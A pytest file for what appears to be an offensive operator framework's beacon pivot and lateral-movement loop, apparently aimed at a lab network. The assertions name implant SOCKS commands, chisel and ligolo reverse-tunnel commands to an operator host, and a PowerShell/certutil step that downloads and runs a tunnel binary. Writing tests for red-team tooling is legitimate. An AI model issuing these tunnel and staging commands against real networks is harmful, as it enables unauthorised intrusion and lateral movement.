"""Tests for the operator-side beacon pivot planner and loop wiring."""

from __future__ import annotations

from pathlib import Path

from modules import beacon_loop
from modules.loop import beacon_pivot


def test_client_ip_extracts_dotted_address():
    assert beacon_pivot.client_ip("beacon_192_168_56_10_4c7fb69777e2") == "192.168.56.10"
    assert beacon_pivot.client_ip("no-ip-here") == ""


def test_parse_socks_ready_last_wins():
    records = [
        {"output": "SOCKS_READY 1080"},
        {"output": "noise"},
        {"output": "SOCKS_READY 1081"},
    ]
    assert beacon_pivot.parse_socks_ready(records) == 1081
    assert beacon_pivot.parse_socks_ready([]) is None


def test_parse_proxy_ready_pairs():
    records = [
        {"output": "Proxy started: 0.0.0.0:18080 -> 10.0.0.5:445"},
        {"output": "Proxy started: 0.0.0.0:18081 -> 10.0.0.5:5985"},
    ]
    assert beacon_pivot.parse_proxy_ready(records) == [
        ("0.0.0.0:18080", "10.0.0.5:445"),
        ("0.0.0.0:18081", "10.0.0.5:5985"),
    ]


def test_pivot_and_stop_commands_clamp_port():
    assert beacon_pivot.pivot_command(1080) == "socks:1080"
    assert beacon_pivot.stop_command(70000) == "stop_socks:65535"


def test_write_proxychains_and_filter(tmp_path):
    config = beacon_pivot.write_proxychains(tmp_path, "192.168.56.10", 1080)
    assert config is not None and config.is_file()
    body = config.read_text()
    assert "socks5 192.168.56.10 1080" in body
    filtered = beacon_pivot.proxychains_filter(config)("python3 x.py")
    assert filtered.startswith("proxychains4 -q -f ")
    assert filtered.endswith("python3 x.py")
    assert beacon_pivot.write_proxychains(tmp_path, "", 1080) is None


def test_run_lateral_missing_chain_returns_none(monkeypatch, tmp_path):
    import modules.chain_registry as registry

    monkeypatch.setattr(registry, "get", lambda _name: None)
    assert beacon_pivot.run_lateral("10.0.0.5", sessions_dir=tmp_path) is None


def _pivot_records(socks_ready: bool) -> list[dict]:
    records = [
        {"client": "linux", "command": "discover:", "output": "done", "discovered_ips": "192.168.56.20"},
        {"client": "linux", "command": "id", "output": "uid=0(root)"},
    ]
    if socks_ready:
        records.append({"client": "linux", "command": "socks:1080", "output": "SOCKS_READY 1080"})
    return records


def _run(monkeypatch, records, runner):
    monkeypatch.setattr(beacon_loop, "read_records", lambda *_a, **_k: list(records))
    monkeypatch.setattr(beacon_loop, "queue_beacon_command", lambda *_a, **_k: True)
    monkeypatch.setattr(beacon_loop, "_record_new_peers", lambda *_a, **_k: 0)
    monkeypatch.setattr(beacon_loop, "_scope_predicate", lambda: (lambda _ip: True))
    config = beacon_loop.BeaconLoopConfig(
        client_id="beacon_192_168_56_10_4c7fb69777e2",
        goal="lateral movement",
        rounds=1,
        round_interval_s=0,
        llm_enabled=False,
        platform="linux",
        pivot_mode="listener",
    )
    return beacon_loop.run_beacon_loop(
        config,
        log=lambda _line: None,
        sleep=lambda _s: None,
        sessions_dir=Path("sessions"),
        lateral_runner=runner,
    )


def test_beacon_loop_pivot_queues_socks(monkeypatch):
    report = _run(monkeypatch, _pivot_records(socks_ready=False), lambda peers, opts: None)
    assert "socks:1080" in report.commands_queued


def test_beacon_loop_pivot_runs_lateral_when_ready(monkeypatch):
    calls: list[tuple[list[str], dict]] = []

    def runner(peers, options):
        calls.append((peers, options))

    report = _run(monkeypatch, _pivot_records(socks_ready=True), runner)
    assert calls, "lateral_runner must be called once SOCKS_READY is seen"
    peers, options = calls[0]
    assert "192.168.56.20" in peers
    assert options["pivot_host"] == "192.168.56.10"
    assert options["pivot_port"] == 1080
    assert any("lateral chain started" in note for note in report.notes)


def test_reverse_pivot_commands():
    from modules.loop import reverse_pivot

    chisel = reverse_pivot.chisel_command("192.168.122.1", 9090, 8080)
    assert "chisel.exe" in chisel
    assert "client 192.168.122.1:8080 R:socks" in chisel
    ligolo = reverse_pivot.ligolo_command("192.168.122.1", 9090, 11601)
    assert "ligolo-agent.exe" in ligolo
    assert "-connect 192.168.122.1:11601" in ligolo


def test_reverse_pivot_prefers_chisel(monkeypatch):
    from modules.loop import reverse_pivot

    started: list[str] = []

    class _Handle:
        tool = "chisel"
        command = "cmd"
        socks_host = "127.0.0.1"
        socks_port = 1080

        def ready(self):
            return True

        def cleanup(self):
            pass

    def fake_start(tool, host, **kwargs):
        started.append(tool)
        return _Handle()

    monkeypatch.setattr(reverse_pivot, "available_tools", lambda: ["chisel", "ligolo"])
    monkeypatch.setattr(reverse_pivot, "start", fake_start)
    handle = reverse_pivot.start_with_fallback("192.168.122.1", wait=1, poll=0)
    assert handle.ready()
    assert started == ["chisel"]


def test_beacon_loop_reverse_pivot_queues_and_runs(monkeypatch):
    from modules.loop import reverse_pivot

    class _Handle:
        tool = "chisel"
        command = "powershell fetch-chisel"
        socks_host = "127.0.0.1"
        socks_port = 1080

        def ready(self):
            return True

        def cleanup(self):
            pass

    monkeypatch.setattr(reverse_pivot, "available_tools", lambda: ["chisel"])
    monkeypatch.setattr(reverse_pivot, "start", lambda tool, host, **kwargs: _Handle())
    queued: list[str] = []
    calls: list[tuple[list[str], dict]] = []

    monkeypatch.setattr(beacon_loop, "read_records", lambda *_a, **_k: _pivot_records(socks_ready=False))
    monkeypatch.setattr(
        beacon_loop,
        "queue_beacon_command",
        lambda cid, cmd, sessions_dir=None: queued.append(cmd) or True,
    )
    monkeypatch.setattr(beacon_loop, "_record_new_peers", lambda *_a, **_k: 0)
    monkeypatch.setattr(beacon_loop, "_scope_predicate", lambda: (lambda _ip: True))
    monkeypatch.setattr(beacon_loop, "_delivery_endpoint", lambda *_a, **_k: ("192.168.122.1", "4444"))
    config = beacon_loop.BeaconLoopConfig(
        client_id="beacon_192_168_56_10_4c7fb69777e2",
        goal="lateral movement",
        rounds=1,
        round_interval_s=0,
        llm_enabled=False,
        platform="linux",
        pivot_mode="reverse",
    )
    beacon_loop.run_beacon_loop(
        config,
        log=lambda _line: None,
        sleep=lambda _s: None,
        sessions_dir=Path("sessions"),
        lateral_runner=lambda peers, options: calls.append((peers, options)),
    )
    assert "powershell fetch-chisel" in queued
    assert calls
    assert calls[0][1]["pivot_host"] == "127.0.0.1"
    assert calls[0][1]["pivot_port"] == 1080


def test_reverse_pivot_command_verifies_download_digest():
    from modules.loop import reverse_pivot

    command = reverse_pivot.chisel_command(
        "192.168.122.1", 9090, 8080, url_name="chisel_deadbeef.exe", sha256="A" * 64
    )
    assert "http://192.168.122.1:9090/chisel_deadbeef.exe" in command
    assert "certutil -hashfile" in command
    assert "a" * 64 in command
    assert "Remove-Item -Force" in command


def test_stage_client_binary_is_one_time(tmp_path, monkeypatch):
    from modules.loop import reverse_pivot

    monkeypatch.setattr(reverse_pivot, "PIVOT_DIR", tmp_path)
    source = tmp_path / "chisel.exe"
    source.write_bytes(b"binary")
    serve_dir, name, digest = reverse_pivot._stage_client_binary(source, "chisel")
    assert (serve_dir / name).read_bytes() == b"binary"
    assert name.startswith("chisel_") and name.endswith(".exe")
    assert len(digest) == 64
